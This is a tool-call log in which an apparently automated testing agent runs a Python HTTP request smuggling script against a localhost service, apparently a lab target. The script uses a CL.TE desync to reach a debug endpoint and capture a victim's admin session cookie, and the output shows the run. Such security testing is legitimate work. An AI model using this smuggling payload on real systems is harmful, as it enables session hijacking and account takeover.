# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3MrHqJ2ki7HGmVCAJJT2ZHn21c4
- **Identifier**: smuggle_capture_victim_cookie

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'EOF'
    import socket, time, re

    COOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'

    def smug(inner, follow, outer_path='/'):
        body=('0\r\n\r\n'+inner).encode()
        data=(f'POST {outer_path} HTTP/1.1\r\nHost: 127.0.0.1:32862\r\nCookie: session={COOKIE}\r\nContent-Length: {len(body)}\r\nTransfer-Encoding: chunked\r\n\r\n').encode()+body
        s=socket.create_connection(('127.0.0.1',32862),timeout=5)
        s.sendall(data); time.sleep(0.8)
        s.sendall(follow.encode())
        s.settimeout(4); buf=b''
        try:
            while True:
                c=s.recv(4096)
                if not c: break
                buf+=c
        except socket.timeout: pass
        s.close()
        return buf

    # capture: smuggle /wifi_settings?debug=session; victim (follow) is GET / -> should return admin session cookie
    buf=smug('GET /wifi_settings?debug=session HTTP/1.1\r\nHost: 127.0.0.1:32862\r\nConnection: keep-alive\r\n\r\n','GET / HTTP/1.1\r\nHost: 127.0.0.1:32862\r\n\r\n')
    open('/tmp/hrs_cap2.bin','wb').write(buf)
    for m in re.finditer(rb'Set-Cookie: session=([^;\r\n]+)', buf):
        print('SETCOOKIE', m.group(1))
    print('LEN', len(buf))
    EOF
runtime_id: 8e726961-be6c-4e6c-936d-dd85613c8bf6
shell: ""
timeout: 60
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 4878,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 60 seconds timeout
[info] Stdout(stream):
SETCOOKIE b'0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'
LEN 4392

[info] Process observation complete in 4878ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/66_session_20261201_8e726/task_react-http12700132862when_using_comp-3MrHMmdm/tool_calls/16_bash_smuggle_capture_victim_cookie/manifest.json)
